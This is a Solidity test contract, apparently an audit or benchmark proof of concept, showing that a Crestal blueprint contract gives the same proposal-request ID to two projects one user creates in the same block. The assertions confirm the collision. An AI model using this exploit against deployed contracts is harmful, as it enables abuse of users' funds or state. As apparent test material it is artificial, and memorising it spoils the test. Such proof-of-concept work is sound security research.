// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L05_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        // The whitelist entry point blocks a second same-block call ("User already created agent"),
        // and every createAgent path re-uses setProjectId which rejects an existing projectId.
        // The reachable collision is the proposal-request ID: it omits projectId and serverURL,
        // so two distinct projects created by the same user in the same block collide.
        address user = vm.addr(0xB0B5);
        string memory rec = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1fQ";
        string memory url1 = "https://app.crestal.network/a";
        string memory url2 = "https://app.crestal.network/b";

        bytes32 p1 = keccak256("L05-project-1");
        bytes32 p2 = keccak256("L05-project-2");

        vm.startPrank(user);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequest(p1, rec, url1);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequest(p2, rec, url2);
        vm.stopPrank();

        // Both calls succeeded, yet they derived the same requestID.
        assertEq(rid1, rid2, "L05: proposal requestIDs differ - no collision");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, stored2, "L05: projects do not share requestID");
        assertEq(stored1, rid1, "L05: stored requestID mismatch");

        // Two distinct proposal requests were counted but only one unique ID exists.
        assertEq(blueprint.totalProposalRequest(), 2, "L05: request count mismatch");
    }
}
